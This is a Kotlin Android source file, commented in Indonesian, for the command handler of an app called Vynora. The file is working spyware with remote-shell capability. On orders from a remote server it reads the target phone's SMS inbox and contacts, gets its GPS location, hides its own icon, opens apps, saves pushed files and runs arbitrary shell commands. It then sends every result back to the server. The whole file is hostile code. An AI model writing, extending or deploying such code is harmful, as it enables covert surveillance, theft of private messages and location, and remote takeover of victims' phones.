package com.vynora.monitor

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.location.LocationManager
import android.media.AudioAttributes
import android.media.MediaPlayer
import android.os.BatteryManager
import android.os.Environment
import android.util.Base64
import androidx.core.content.ContextCompat
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.BufferedReader
import java.io.File
import java.io.FileOutputStream
import java.io.IOException
import java.io.InputStreamReader
import java.util.concurrent.TimeUnit

object CommandExecutor {
    private val API_BASE = "https://vynora-shadow.vercel.app"
    
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    // Variabel untuk menyimpan pemutar audio
    private var mediaPlayer: MediaPlayer? = null

    fun execute(context: Context, deviceId: String, action: String, payload: JSONObject) {
        Thread {
            var resultOutput = ""
            var isError = false
            try {
                if (action == "shell") {
                    val cmd = payload.optString("command").trim()
                    resultOutput = when {
                        cmd == "help" -> printHelp()
                        cmd == "get_sms" -> readSms(context)
                        cmd == "get_contacts" -> readContacts(context)
                        cmd == "get_battery" -> getBatteryLevel(context)
                        cmd == "get_location" -> getLocation(context)
                        cmd == "hide_app" -> hideApp(context)
                        cmd == "show_app" -> showApp(context)
                        cmd.startsWith("open ") -> openApp(context, cmd.replace("open ", ""))
                        
                        // FITUR AUDIO BARU
                        cmd.startsWith("play_audio ") -> playAudio(cmd.replace("play_audio ", "").trim())
                        cmd == "stop_audio" -> stopAudio()
                        
                        else -> runShellCommand(cmd)
                    }
                } else if (action == "transfer_file") {
                    resultOutput = saveFile(payload.optString("filename"), payload.optString("data"))
                } else {
                    resultOutput = "Error: Perintah tidak dikenali"
                    isError = true
                }
            } catch (e: Throwable) {
                resultOutput = "Crash Prevented: ${e.localizedMessage}"
                isError = true
            }
            
            if (resultOutput.startsWith("Error") || resultOutput.startsWith("Gagal")) {
                isError = true
            }
            
            sendResultToServer(deviceId, resultOutput, isError)
        }.start()
    }

    private fun printHelp(): String {
        return """
            === VYNORA SHELL HELP ===
            [1] help : Menampilkan menu ini.
            [2] get_battery : Persentase baterai HP target.
            [3] get_location : Koordinat GPS terakhir HP target.
            [4] get_sms : 10 pesan SMS terakhir.
            [5] get_contacts : 20 kontak pertama di HP target.
            [6] hide_app / show_app : Sembunyikan/munculkan ikon Vynora.
            [7] open <nama.paket> : Buka aplikasi (Cth: open com.whatsapp).
            [8] play_audio <path> : Memutar file audio (Cth: play_audio /sdcard/Download/lagu.mp3).
            [9] stop_audio : Menghentikan pemutaran audio.
            [10] Perintah Linux : pm list packages, ls -la /sdcard/, dll.
            =========================
        """.trimIndent()
    }

    // ==========================================
    // FITUR AUDIO PLAYER
    // ==========================================
    private fun playAudio(filePath: String): String {
        return try {
            stopAudio() // Hentikan lagu sebelumnya jika sedang diputar
            
            mediaPlayer = MediaPlayer().apply {
                setAudioAttributes(
                    AudioAttributes.Builder()
                        .setContentType(AudioAttributes.CONTENT_TYPE_MUSIC)
                        .setUsage(AudioAttributes.USAGE_MEDIA)
                        .build()
                )
                setDataSource(filePath)
                prepare() // Siapkan file
                start()   // Mulai putar
            }
            "Memutar audio: $filePath"
        } catch (e: Exception) {
            "Error memutar audio: ${e.message} (Pastikan path file benar)"
        }
    }

    private fun stopAudio(): String {
        return try {
            mediaPlayer?.let {
                if (it.isPlaying) {
                    it.stop()
                }
                it.release()
            }
            mediaPlayer = null
            "Audio dihentikan."
        } catch (e: Exception) {
            "Error menghentikan audio: ${e.message}"
        }
    }

    // ==========================================
    // FUNGSI LAINNYA (TIDAK BERUBAH)
    // ==========================================
    private fun runShellCommand(command: String): String {
        val output = StringBuilder()
        try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", command))
            val reader = BufferedReader(InputStreamReader(process.inputStream))
            val errorReader = BufferedReader(InputStreamReader(process.errorStream))
            
            var line: String?
            while (reader.readLine().also { line = it } != null) { output.append(line).append("\n") }
            while (errorReader.readLine().also { line = it } != null) { output.append(line).append("\n") }
            process.waitFor()
            
            return if (output.isEmpty()) "Perintah dieksekusi (sukses tanpa output)." else output.toString()
        } catch (e: Exception) {
            return "Error Eksekusi: ${e.message}"
        }
    }

    private fun getBatteryLevel(context: Context): String {
        return try {
            val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            var level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
            if (level == Int.MIN_VALUE || level <= 0) {
                val intent = context.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
                val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
                val levelExtra = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
                level = if (scale > 0 && levelExtra >= 0) (levelExtra * 100 / scale) else 0
            }
            "Baterai Target: $level%"
        } catch (e: Exception) {
            "Error Baterai: ${e.message}"
        }
    }

    private fun getLocation(context: Context): String {
        return try {
            val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            var bestLocation: android.location.Location? = null
            for (provider in lm.getProviders(true)) {
                val loc = lm.getLastKnownLocation(provider)
                if (loc != null) {
                    if (bestLocation == null || loc.accuracy < bestLocation.accuracy) {
                        bestLocation = loc
                    }
                }
            }
            if (bestLocation != null) {
                "Lokasi Target Ditemukan:\nLatitude: ${bestLocation.latitude}\nLongitude: ${bestLocation.longitude}\nAkurasi: ${bestLocation.accuracy} meter\nSumber: ${bestLocation.provider}\nWaktu: ${java.util.Date(bestLocation.time)}"
            } else {
                "Gagal Mendapatkan Lokasi.\nPastikan GPS aktif & izin 'Sepanjang Waktu' diberikan."
            }
        } catch (e: SecurityException) {
            "Error: Izin lokasi ditolak oleh sistem Android."
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun openApp(context: Context, packageName: String): String {
        return try {
            var intent = context.packageManager.getLaunchIntentForPackage(packageName.trim())
            if (intent != null) {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_RESET_TASK_IF_NEEDED)
                context.startActivity(intent)
                return "Berhasil membuka aplikasi di Target: $packageName (Direct)"
            }
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", "monkey -p $packageName -c android.intent.category.LAUNCHER 1"))
            process.waitFor()
            if (process.exitValue() == 0) {
                "Berhasil membuka aplikasi di Target: $packageName (Shell)"
            } else {
                "Gagal: Aplikasi $packageName tidak terpasang atau tidak memiliki launcher."
            }
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun hideApp(context: Context): String {
        return try {
            val componentName = android.content.ComponentName(context, "com.vynora.monitor.MainActivity")
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            "Ikon Vynora berhasil disembunyikan dari HP target."
        } catch (e: Exception) {
            "Error: Gagal menyembunyikan: ${e.message}"
        }
    }

    private fun showApp(context: Context): String {
        return try {
            val componentName = android.content.ComponentName(context, "com.vynora.monitor.MainActivity")
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
            "Ikon Vynora berhasil dimunculkan kembali di HP target."
        } catch (e: Exception) {
            "Error: Gagal memunculkan: ${e.message}"
        }
    }

    private fun readSms(context: Context): String {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            return "Error: Izin SMS belum diberikan! Silakan klik 'Berikan Izin' di aplikasi Vynora pada HP target."
        }
        
        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(android.net.Uri.parse("content://sms/inbox"), null, null, null, "date DESC LIMIT 10")
            if (cursor == null) return "Error: Cursor SMS null (Sistem menolak akses)."
            
            cursor.use {
                if (it.moveToFirst()) {
                    val addressIdx = it.getColumnIndex("address")
                    val bodyIdx = it.getColumnIndex("body")
                    if (addressIdx < 0 || bodyIdx < 0) return "Error: Kolom SMS tidak ditemukan."
                    
                    do {
                        sb.append("Dari: ${it.getString(addressIdx) ?: "Unknown"}\nPesan: ${it.getString(bodyIdx) ?: ""}\n-------------------\n")
                    } while (it.moveToNext())
                } else {
                    return "Tidak ada SMS ditemukan di inbox HP target."
                }
            }
        } catch (e: Exception) { 
            return "Error: Gagal membaca SMS (${e.message})" 
        }
        return if (sb.isEmpty()) "Inbox SMS kosong." else sb.toString()
    }

    private fun readContacts(context: Context): String {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            return "Error: Izin Kontak belum diberikan! Silakan klik 'Berikan Izin' di aplikasi Vynora pada HP target."
        }

        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            if (cursor == null) return "Error: Cursor Kontak null (Sistem menolak akses)."

            cursor.use {
                if (it.moveToFirst()) {
                    val nameIdx = it.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                    val numberIdx = it.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)
                    if (nameIdx < 0 || numberIdx < 0) return "Error: Kolom Kontak tidak ditemukan."

                    var count = 0
                    do {
                        if (count >= 20) break
                        sb.append("${it.getString(nameIdx) ?: "Tanpa Nama"} : ${it.getString(numberIdx) ?: "-"}\n")
                        count++
                    } while (it.moveToNext())
                } else {
                    return "Tidak ada kontak ditemukan di HP target."
                }
            }
        } catch (e: Exception) { 
            return "Error: Gagal membaca kontak (${e.message})" 
        }
        return if (sb.isEmpty()) "Daftar kontak kosong." else sb.toString()
    }

    private fun saveFile(filename: String, base64Data: String): String {
        return try {
            val decodedBytes = Base64.decode(base64Data, Base64.DEFAULT)
            val vynoraDir = File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS), "Vynora")
            if (!vynoraDir.exists()) vynoraDir.mkdirs()
            val file = File(vynoraDir, filename)
            val fos = FileOutputStream(file)
            fos.write(decodedBytes)
            fos.close()
            "File berhasil disimpan di HP target: ${file.absolutePath}"
        } catch (e: Exception) {
            "Error: Gagal menyimpan file (${e.message})"
        }
    }

    private fun sendResultToServer(deviceId: String, output: String, isError: Boolean) {
        try {
            val json = JSONObject().apply {
                put("device_id", deviceId)
                put("status", if (isError) "error" else "success")
                put("output", output)
            }
            val body = json.toString().toRequestBody("application/json".toMediaType())
            val req = Request.Builder().url("$API_BASE/api/terminal/return").post(body).build()
            client.newCall(req).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) { response.close() }
            })
        } catch (_: Exception) {}
    }
}
